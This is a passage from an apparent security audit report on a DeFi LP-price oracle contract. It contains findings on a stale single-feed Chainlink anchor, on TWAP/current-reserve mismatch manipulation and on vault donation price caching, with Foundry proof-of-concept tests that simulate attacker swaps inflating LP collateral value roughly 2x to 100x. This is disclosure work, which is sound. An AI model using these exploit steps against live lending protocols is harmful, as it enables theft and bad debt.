  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

    // pull latest data
    (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

    // if a price is older than our preset heartbeat, we're in trouble
    if (block.timestamp - updatedAt > heartbeat) {
      revert PriceStale();
    }

    // you mean we can't have negative prices?
    if (price <= 0) {
      revert PriceInvalid();
    }

    // make sure the sequencer is up
    // uint80 roundID int256 sequencerAnswer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound
    (, int256 sequencerAnswer, uint256 startedAt,,) = sequencerUptimeFeed.latestRoundData();

    // Answer == 0: L2 Sequencer is up
    // Answer == 1: L2 Sequencer is down
    if (sequencerAnswer == 1) {
      revert SequencerDown();
    }

    // Make sure a grace period of one hour has passed after the sequencer is back up.
    uint256 timeSinceUp = block.timestamp - startedAt;
    if (timeSinceUp < 3600) {
      revert GracePeriodNotOver();
    }

    currentPrice = uint256(price);
  }
```
</details>

  - `getChainlinkPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L364)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }

  // by default we use 0.01 tokens in this function to more accurately price small pools
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }
```
</details>

  - `getTwapPrice()`
  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-453](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L453)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
  }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/interfaces/oracles/IChainlinkOracle.sol:5-18](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/interfaces/oracles/IChainlinkOracle.sol#L5-L18)

</summary>

```solidity
  function decimals() external view returns (uint8 _decimals);
  function description() external view returns (string memory _description);
  function getAnswer(uint256 _roundId) external view returns (int256 _answer);
  function getRoundData(uint256 __roundId)
    external
    view
    returns (uint256 _roundId, int256 _answer, uint256 _startedAt, uint256 _updatedAt, uint256 _answeredInRound);
  function getTimestamp(uint256 _roundId) external view returns (uint256 _timestamp);
  function latestAnswer() external view returns (int256 _latestAnswer);
  function latestRound() external view returns (uint256 _latestRound);
  function latestRoundData()
    external
    view
    returns (uint256 _roundId, int256 _answer, uint256 _startedAt, uint256 _updatedAt, uint256 _answeredInRound);
```
</details>

  - `latestRoundData()`

### Recommendation
For borrowable collateral, require independent fresh Chainlink feeds for both LP tokens to ensure each asset has its own absolute USD anchor. If one-feed support is retained, consider adding single-feed-specific protections. A stricter maximum age for the sole anchor, independent of the feed's configured heartbeat, can reduce the window during which a stale answer is accepted. Applying a conservative haircut to one-feed LP prices would account for the risk that both sides of the LP share the same absolute anchor. Additional safeguards such as divergence caps between the TWAP ratio and current pool ratio, or requiring a secondary oracle confirmation when the anchored token moves sharply, can further reduce exposure. These changes would prevent a heartbeat-valid stale answer from scaling both assets at full value.

```solidity
function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
  address feedAddress;
  uint256 heartbeat;
  if (_tokenIndex == 0) {
    feedAddress = token0Feed;
    heartbeat = token0Heartbeat;
  } else {
    feedAddress = token1Feed;
    heartbeat = token1Heartbeat;
  }

  (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

  // For one-feed deployments, enforce a stricter maximum age for the sole anchor:
  uint256 maxAge = heartbeat;
  if ((token0Feed == address(0) && _tokenIndex == 1) || (token1Feed == address(0) && _tokenIndex == 0)) {
    maxAge = heartbeat / 2; // Example: halve the allowed staleness for a single-anchor scenario.
  }

  if (block.timestamp - updatedAt > maxAge) {
    revert PriceStale();
  }

  if (price <= 0) {
    revert PriceInvalid();
  }

  // ... sequencer checks remain ...

  currentPrice = uint256(price);
}
```

Alternatively, governance may choose to limit one-feed oracles to non-borrowable contexts or apply a one-feed haircut in the downstream collateral valuation logic.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedStaleAnchorPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {MockChainlinkFeed, MockVeloPool, PoCBase} from './PoC.t.sol';

/// @notice PoC: a heartbeat-valid stale Chainlink answer on the sole fed token scales the whole LP valuation.
contract SingleFeedStaleAnchorPoC is PoCBase {
  uint96 internal constant ONE_HOUR_HEARTBEAT = 3600;

  uint256 internal constant TRUE_WETH_PRICE = 1000e8;
  uint256 internal constant STALE_WETH_PRICE = 2000e8;
  uint256 internal constant TRUE_USDC_PRICE = 1e8;

  uint256 internal constant LP_SUPPLY = 1000 * 1e18;
  uint256 internal constant WETH_RESERVES = 100 * 1e18;
  uint256 internal constant USDC_RESERVES = 100_000 * 1e6;
  uint256 internal constant COLLATERAL_FACTOR = 75e16; // 75%, like a typical borrowable collateral factor.

  function _deployWithOneHourHeartbeat(
    MockVeloPool _pool,
    address _feed0,
    address _feed1
  ) internal returns (PessimisticVeloSingleOracle) {
    return new PessimisticVeloSingleOracle(
      address(_pool), _feed0, _feed1, ONE_HOUR_HEARTBEAT, ONE_HOUR_HEARTBEAT, POINTS, address(this)
    );
  }

  function _maxDebt(uint256 _lpPrice, uint256 _lpAmount) internal pure returns (uint256) {
    // _lpPrice has Chainlink's 8 decimals and LP amounts are 18-decimal tokens.
    return (((_lpPrice * _lpAmount) / 1e18) * COLLATERAL_FACTOR) / 1e18;
  }

  function test_singleFeedStaleAnchorOvervaluesEntireLpAndBreaksBorrowingInvariant() public {
    _mockSequencerUp();

    // Current market/TWAP state after a fast WETH move from $2,000 to $1,000:
    // 100 WETH : 100,000 USDC, i.e. 1 WETH = 1,000 USDC. The sole WETH Chainlink feed is still reporting
    // $2,000, but it updated 3,599 seconds ago, so getChainlinkPrice() accepts it under a one-hour heartbeat.
    MockVeloPool pool = _newMockPool(WETH, USDC, false, 1e18, 1e6);
    pool.setTotalSupply(LP_SUPPLY);
    pool.setConstantObservations(WETH_RESERVES, USDC_RESERVES, POINTS + 1);

    MockChainlinkFeed staleWethFeed = _newFeed(int256(STALE_WETH_PRICE));
    staleWethFeed.set(int256(STALE_WETH_PRICE), block.timestamp - (ONE_HOUR_HEARTBEAT - 1));

    MockChainlinkFeed trueWethFeed = _newFeed(int256(TRUE_WETH_PRICE));
    MockChainlinkFeed trueUsdcFeed = _newFeed(int256(TRUE_USDC_PRICE));

    // Vulnerable one-feed configuration: token0/WETH is the only USD anchor; token1/USDC is derived from TWAP.
    PessimisticVeloSingleOracle vulnerableOracle =
      _deployWithOneHourHeartbeat(pool, address(staleWethFeed), address(0));

    // Ground truth oracle for the same pool after the move: both assets have fresh independent USD prices.
    PessimisticVeloSingleOracle trueMarketOracle =
      _deployWithOneHourHeartbeat(pool, address(trueWethFeed), address(trueUsdcFeed));

    // Comparator: if USDC had its own feed, only the WETH side is stale, so the LP error is sqrt(2), not 2x.
    PessimisticVeloSingleOracle dualFeedWithOnlyWethStale =
      _deployWithOneHourHeartbeat(pool, address(staleWethFeed), address(trueUsdcFeed));

    (uint256 staleWethPrice, uint256 inferredUsdcPrice) = vulnerableOracle.getTokenPrices();
    assertEq(staleWethPrice, STALE_WETH_PRICE);
    assertEq(inferredUsdcPrice, 2 * TRUE_USDC_PRICE);

    uint256 trueLpPrice = trueMarketOracle.getCurrentPoolPrice(false);
    uint256 vulnerableLpPrice = vulnerableOracle.getCurrentPoolPrice(false);
    uint256 dualFeedStaleLpPrice = dualFeedWithOnlyWethStale.getCurrentPoolPrice(false);

    // Because the stale WETH price is reused to infer USDC's USD price, the whole LP is overvalued by ~2x.
    assertGe(vulnerableLpPrice, (trueLpPrice * 1999) / 1000);
    assertLe(vulnerableLpPrice, (trueLpPrice * 2001) / 1000);

    // With an independent USDC feed, the same stale WETH answer would be materially less damaging (~sqrt(2)).
    assertGt(vulnerableLpPrice, dualFeedStaleLpPrice);
    assertLt(dualFeedStaleLpPrice, (trueLpPrice * 15) / 10);

    // Concrete impact for a borrowable collateral market: the stale single-feed oracle allows nearly twice the debt.
    uint256 debtAllowedByVulnerableOracle = _maxDebt(vulnerableLpPrice, LP_SUPPLY);
    uint256 debtAllowedAtTrueMarket = _maxDebt(trueLpPrice, LP_SUPPLY);

    assertGt(debtAllowedByVulnerableOracle, debtAllowedAtTrueMarket);
    assertGe(debtAllowedByVulnerableOracle, (debtAllowedAtTrueMarket * 1999) / 1000);

    // If the borrower mints the oracle-allowed amount during the stale window, the position is already unsafe at the
    // true market price, demonstrating excess debt/bad-debt risk caused by the oracle composition.
    uint256 excessDebt = debtAllowedByVulnerableOracle - debtAllowedAtTrueMarket;
    assertGt(excessDebt, 149_000 * 1e8);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedStaleAnchorPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that a heartbeat-valid stale Chainlink answer on the sole fed token causes the oracle to infer the unfed token price from that stale anchor, overvaluing the entire LP by about 2x. It also shows a modeled borrowing invariant break: debt allowed by the stale single-feed oracle exceeds debt supportable at true market value.

<a id="m-11-single-feed-volatile-lp-oracle-mixes-stale-twap-prices-with-current-reserves"></a>

## <span style="color:#eab308; font-weight:700;">M-11</span> Single-feed volatile LP oracle mixes stale TWAP prices with current reserves

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When a volatile Velodrome LP has only one Chainlink-priced token, the oracle derives the other token's USD price from historical TWAP observations but values the LP supply using current reserve balances. An attacker can manipulate the pool by establishing favorable TWAP observations, then extracting the externally priced asset or inflating reserves with cheap unfed tokens before the oracle reads the LP price. This mismatch between historical pricing inputs and current reserve state can materially overvalue LP collateral and expose downstream lending protocols to bad debt.

### Description
The `PessimisticVeloSingleOracle` supports volatile Velodrome LPs where only one token has a Chainlink feed. When `getTokenPrices()` encounters a single feed at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363`, it computes the missing token's USD price by querying `getTwapPrice()` with historical Velodrome observations and inverting the result against the Chainlink price. Meanwhile, `_getFairReservesPricing()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452` uses the volatile formula `sqrt(reserve0 * reserve1)` multiplied by the token prices and divides by `totalSupply()`, where reserves come from the pool's current `getReserves()` call rather than the same historical window.

An attacker can exploit this temporal decoupling by maintaining a high Chainlink-asset / low unfed-token reserve state for the TWAP observation period, causing `getTokenPrices()` to assign a very high USD price to the unfed token. After the observations are recorded, the attacker swaps a large quantity of the unfed token into the pool and withdraws most of the Chainlink-priced asset. The constant-product invariant `reserve0 * reserve1` remains approximately unchanged, so `sqrt(reserve0 * reserve1)` and the oracle's reported LP price also remain high despite the pool now containing little externally priced collateral. Alternatively, the attacker can donate unfed tokens directly to reserves without minting new LP supply, increasing the current product while the TWAP-derived unfed-token price stays elevated.

The proof-of-concept demonstrates a volatile pool with 1000 USDC and 1 unfed token seeded into TWAP observations, implying an unfed-token price of $1,000. After an attacker-style swap extracts 990 USDC and injects 99 unfed tokens, the oracle's `getCurrentPoolPrice(false)` reports the LP at approximately $2,000 while a same-reserve reference using the current ratio falls to about $20. The overvaluation is about 100x. If a downstream lending integration accepts this LP as collateral and allows borrowing against the inflated valuation, the protocol becomes undercollateralized when the attacker defaults, leaving only an LP backed almost entirely by the illiquid or attacker-controlled unfed token.

### Impact Explanation
A borrower using a manipulated single-feed volatile LP as collateral can recover most of the Chainlink-priced asset used to establish the favorable TWAP, or can inflate current reserves with cheap or self-issued unfed tokens, before triggering the oracle valuation. The resulting overvaluation can be substantial—100x in the demonstrated scenario—and allows the attacker to borrow far more than the LP's actual externally backed value. When the borrower defaults, the downstream protocol or its backstop participants are left holding bad debt secured only by the illiquid unfed token.

### Likelihood Explanation
The swap-based reserve rotation is attacker-reachable through standard AMM operations once a vulnerable pool is onboarded. However, the configuration itself is privileged: a deployer or downstream integration must accept a volatile single-feed LP involving a low-liquidity or attacker-controlled unfed token. The in-repository vault relayer uses pessimistic pricing via `getCurrentPoolPrice(true)`, so exploiting that path also requires an approved updater to record the manipulated value into daily lows before lower honest updates replace it.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L452)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/interfaces/external/IVeloPool.sol:6-12](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/interfaces/external/IVeloPool.sol#L6-L12), [src/interfaces/external/IVeloPool.sol:30-39](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/interfaces/external/IVeloPool.sol#L30-L39)

</summary>

```solidity
interface IVeloPool is IERC20 {
  struct Observation {
    uint256 timestamp;
    uint256 reserve0Cumulative;
    uint256 reserve1Cumulative;
  }


... [lines 13-29 truncated]

  function observationLength() external view returns (uint256);

  function observations(uint256 index) external view returns (Observation memory);

  function getReserves() external view returns (uint256 _reserve0, uint256 _reserve1, uint256 _blockTimestampLast);

  function metadata()
    external
    view
    returns (uint256 dec0, uint256 dec1, uint256 r0, uint256 r1, bool st, address t0, address t1);
```
</details>

  - `Observation`, `observationLength()`, `observations()`, `getReserves()`, `metadata()`

### Recommendation
Restrict volatile LP collateral to pools where both tokens have independent, fresh external price feeds. If single-feed volatile pools must remain supported for operational reasons, compute the LP value from reserves drawn from the same TWAP window used to derive the missing token price, and cap the result by a conservative function of the current Chainlink-priced reserve actually present in the pool. This approach prevents unfed-token reserve donations or swaps from artificially inflating collateral value.

Add minimum-liquidity and maximum-TWAP-deviation checks before onboarding any single-feed pool, and reject pools containing tokens that are attacker-controlled, mintable, or otherwise economically illiquid. Consider removing `getCurrentPoolPrice(false)` as a collateral source for single-feed volatile LPs and require pessimistic pricing with frequent permissionless updates and sanity bounds tied to current externally priced reserves. These layered controls reduce the window for manipulation and align the reported LP value with the pool's actual recoverable collateral.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedReserveMismatchPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {FixedPointMathLib} from '@libraries/FixedPointMathLib.sol';
import {MockChainlinkFeed, PoCBase} from './PoC.t.sol';

/// @notice A minimal volatile Velodrome-like pool whose historical observations
/// can remain stale while a public swap updates current reserves.
contract AttackableVolatilePool is IVeloPool {
  string public name = 'Attackable volatile single-feed pool';
  string public symbol = 'aVLP';
  uint8 public decimals = 18;

  uint256 public totalSupply;
  uint256 public reserve0;
  uint256 public reserve1;
  bool public stable;
  address public token0;
  address public token1;

  uint256 internal immutable _decimals0;
  uint256 internal immutable _decimals1;
  Observation[] internal _observations;

  constructor(address _token0, address _token1, uint256 __decimals0, uint256 __decimals1) {
    token0 = _token0;
    token1 = _token1;
    _decimals0 = __decimals0;
    _decimals1 = __decimals1;
    totalSupply = 1e18;
    stable = false;
  }

  function seedConstantTwap(uint256 _reserve0, uint256 _reserve1, uint256 _windows) external {
    delete _observations;
    reserve0 = _reserve0;
    reserve1 = _reserve1;

    uint256 dt = 1800;
    uint256 ts = block.timestamp - (_windows * dt);
    uint256 c0;
    uint256 c1;
    _observations.push(Observation({timestamp: ts, reserve0Cumulative: c0, reserve1Cumulative: c1}));

    for (uint256 i; i < _windows; i++) {
      ts += dt;
      c0 += _reserve0 * dt;
      c1 += _reserve1 * dt;
      _observations.push(Observation({timestamp: ts, reserve0Cumulative: c0, reserve1Cumulative: c1}));
    }
  }

  /// @notice Public constant-product swap: attacker sends the unfed token1 and receives the Chainlink-priced token0.
  function swapExactToken1ForToken0(uint256 _amountIn) external returns (uint256 _amountOut) {
    _amountOut = (reserve0 * _amountIn) / (reserve1 + _amountIn);
    reserve0 -= _amountOut;
    reserve1 += _amountIn;
  }

  function balanceOf(address) external pure returns (uint256) {
    return 0;
  }

  function transfer(address, uint256) external pure returns (bool) {
    return true;
  }

  function allowance(address, address) external pure returns (uint256) {
    return 0;
  }

  function approve(address, uint256) external pure returns (bool) {
    return true;
  }

  function transferFrom(address, address, uint256) external pure returns (bool) {
    return true;
  }

  function quote(address _tokenIn, uint256 _amountIn, uint256) external view returns (uint256 _amountOut) {
    if (_tokenIn == token0) return (_amountIn * reserve1) / reserve0;
    return (_amountIn * reserve0) / reserve1;
  }

  function observationLength() external view returns (uint256) {
    return _observations.length;
  }

  function observations(uint256 _index) external view returns (Observation memory) {
    return _observations[_index];
  }

  function getReserves() external view returns (uint256, uint256, uint256) {
    return (reserve0, reserve1, block.timestamp);
  }

  function metadata() external view returns (uint256, uint256, uint256, uint256, bool, address, address) {
    return (_decimals0, _decimals1, reserve0, reserve1, stable, token0, token1);
  }
}

contract SingleFeedReserveMismatchPoC is PoCBase {
  address internal constant UNFED_TOKEN = address(0xBEEF);

  function test_singleFeedVolatileLpKeepsOldTwapPriceAfterCurrentReserveRotation() public {
    _mockSequencerUp();

    AttackableVolatilePool pool = new AttackableVolatilePool(USDC, UNFED_TOKEN, 1e6, 1e18);

    // Realistic vulnerable configuration: volatile LP with only token0 (USDC) externally priced.
    // The last 2h of observations imply 1 unfed token = 1,000 USDC.
    uint256 initialUsdc = 1000e6;
    uint256 initialUnfed = 1e18;
    pool.seedConstantTwap(initialUsdc, initialUnfed, POINTS);

    MockChainlinkFeed usdcFeed = _newFeed(1e8);
    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(usdcFeed), address(0), POINTS);

    (uint256 price0Before, uint256 twapUnfedPriceBefore) = oracle.getTokenPrices();
    uint256 lpPriceBefore = oracle.getCurrentPoolPrice(false);

    assertEq(price0Before, 1e8);
    assertEq(twapUnfedPriceBefore, 1000e8);

    // Attacker performs a normal AMM swap, sending cheap/self-issued unfed token1 and extracting 99% of USDC.
    vm.prank(address(0xA77ACC));
    uint256 usdcOut = pool.swapExactToken1ForToken0(99e18);

    assertEq(usdcOut, 990e6);

    _assertOracleStayedHighAndLog(oracle, pool, twapUnfedPriceBefore, lpPriceBefore, usdcOut);
  }

  function _assertOracleStayedHighAndLog(
    PessimisticVeloSingleOracle _oracle,
    AttackableVolatilePool _pool,
    uint256 _twapUnfedPriceBefore,
    uint256 _lpPriceBefore,
    uint256 _usdcOut
  ) internal {
    (uint256 currentUsdcReserve, uint256 currentUnfedReserve,) = _pool.getReserves();
    assertEq(currentUsdcReserve, 10e6);
    assertEq(currentUnfedReserve, 100e18);

    // Vulnerability: the oracle derives token1's USD price from old TWAP observations,
    // but values LP supply with the attacker's current reserves. Since xy is unchanged,
    // the LP price stays unchanged even after almost all USDC has been removed.
    (uint256 price0After, uint256 staleTwapUnfedPriceAfter) = _oracle.getTokenPrices();
    uint256 vulnerableLpPriceAfter = _oracle.getCurrentPoolPrice(false);

    assertEq(price0After, 1e8);
    assertEq(staleTwapUnfedPriceAfter, _twapUnfedPriceBefore);
    assertEq(vulnerableLpPriceAfter, _lpPriceBefore);

    // A same-reserve reference using the current reserve ratio would price token1 at $0.10,
    // and the LP at ~1/100 of the vulnerable oracle value.
    uint256 liveUnfedPrice = _deriveUnfedPriceFromCurrentReserves(price0After, currentUsdcReserve, currentUnfedReserve);
    uint256 liveReserveReferenceLpPrice =
      _volatileLpPrice(price0After, liveUnfedPrice, currentUsdcReserve, currentUnfedReserve, _pool.totalSupply());

    emit log_named_decimal_uint('USDC extracted by attacker', _usdcOut, 6);
    emit log_named_decimal_uint('stale TWAP-derived unfed-token price', staleTwapUnfedPriceAfter, 8);
    emit log_named_decimal_uint('current-reserve implied unfed-token price', liveUnfedPrice, 8);
    emit log_named_decimal_uint('vulnerable oracle LP price after attack', vulnerableLpPriceAfter, 8);
    emit log_named_decimal_uint('same-reserve live-ratio reference LP price', liveReserveReferenceLpPrice, 8);

    assertEq(liveUnfedPrice, 0.1e8);
    assertGe(vulnerableLpPriceAfter / liveReserveReferenceLpPrice, 99);
  }

  function _deriveUnfedPriceFromCurrentReserves(
    uint256 _pricedTokenPrice,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal pure returns (uint256) {
    uint256 amountIn = 1e6 / 100; // same 0.01 USDC notional used by getTokenPrices()
    uint256 amountOut = (amountIn * _reserve1) / _reserve0;
    return (_pricedTokenPrice * 1e18) / (amountOut * 100);
  }

  function _volatileLpPrice(
    uint256 _price0,
    uint256 _price1,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _totalSupply
  ) internal pure returns (uint256) {
    uint256 normalizedReserve0 = (_reserve0 * 1e18) / 1e6;
    uint256 normalizedReserve1 = (_reserve1 * 1e18) / 1e18;
    uint256 k = FixedPointMathLib.sqrt(normalizedReserve0 * normalizedReserve1);
    uint256 p = FixedPointMathLib.sqrt(_price0 * 1e16 * _price1);
    return (2 * p * k) / (1e8 * _totalSupply);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedReserveMismatchPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that after an attacker-style swap extracts 990 of 1000 USDC from a volatile single-feed LP, the real oracle entrypoint `getCurrentPoolPrice(false)` still reports the LP price unchanged at about $2,000. A same-reserve live-ratio reference price drops to about $20, showing ~100x overvaluation from mixing stale TWAP-derived unfed-token pricing with manipulated current reserves.

<a id="m-12-transient-vault-donations-can-be-cached-as-collateral-value"></a>

## <span style="color:#eab308; font-weight:700;">M-12</span> Transient vault donations can be cached as collateral value

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
Direct LP token donations to ERC4626 or Yearn V2-style vaults immediately inflate the vault's assets-per-share ratio, which the oracle multiplies by the pessimistic LP price to derive the final vault-share price. When a downstream collateral system caches this inflated price, an attacker can remove the donation, deposit normal-priced vault shares, and borrow against the stale cached valuation, creating bad debt once the real collateral value is revealed.

### Description
The `getCurrentVaultPriceV3()` and `getCurrentVaultPriceV2()` functions in `PessimisticVeloSingleOracle.sol:217-249` compute the vault-share price by multiplying the pessimistic LP token price by the vault's instantaneous assets-per-share ratio. For V3 vaults this ratio comes from `convertToAssets(1e18)`, and for V2 vaults it comes from `ShareValueHelper.sharesToAmount()`, which divides free funds by total supply. Both paths include the vault's current idle LP balance in `totalAssets()`.

The oracle's pessimistic mechanism records only the raw LP token price in `dailyLow` state via `updatePrice()` and `_updatePrice()`. No low-watermark or delay is applied to the vault's assets-per-share multiplier or to the final vault-share price. When an attacker directly transfers LP tokens to the vault without going through the deposit flow, the vault's `totalAssets()` increases immediately. For Yearn V2 vaults, `ShareValueHelper.calculateFreeFunds()` correctly subtracts `lockedProfit` from reported gains, but unsolicited idle donations are not locked or smoothed and appear in the free funds calculation at full value.

The pricing gap becomes exploitable when a consumer caches the oracle output instead of re-reading it after every vault state change. The documented OracleRelayer pattern stores collateral safety and liquidation prices in the SAFE Engine, creating a snapshot that persists after the donation is removed. An attacker who controls most vault shares during the donation can redeem those shares to recover the donated LP, leaving the cached price inflated relative to the vault's post-redemption exchange rate. The attacker then deposits cheaply acquired vault shares as collateral and borrows against the stale high cached price before the consumer refreshes its stored value.

### Impact Explanation
If a supported LP-backed vault is integrated as collateral through a price-caching relayer, a reversible donation inflates the vault assets-per-share multiplier at the moment of the price read. Once the donation is removed, borrowers can deposit normal-priced vault shares while downstream accounting still applies the inflated cached price, allowing debt issuance against collateral with much lower live value and creating bad debt. The PoC demonstrates borrowing $700 against collateral whose live oracle value is only $100.

### Likelihood Explanation
The oracle behavior is reachable and permissionless to read, and the documented OracleRelayer pattern does cache collateral prices. However, profitable exploitation requires a vault collateral integration using these instantaneous vault-share prices, a vault whose totalAssets includes unsolicited idle LP donations, public or attacker-triggerable price snapshot timing, and attacker control of most vault shares so the donation can be recovered instead of gifted to other holders. These conditions are plausible for a newly listed or thin vault market but remain constrained deployment and liquidity preconditions.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:217-249](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L217-L249)

</summary>

```solidity
  function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IERC4626 vault = IERC4626(_vault);
    address _pool = vault.asset();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
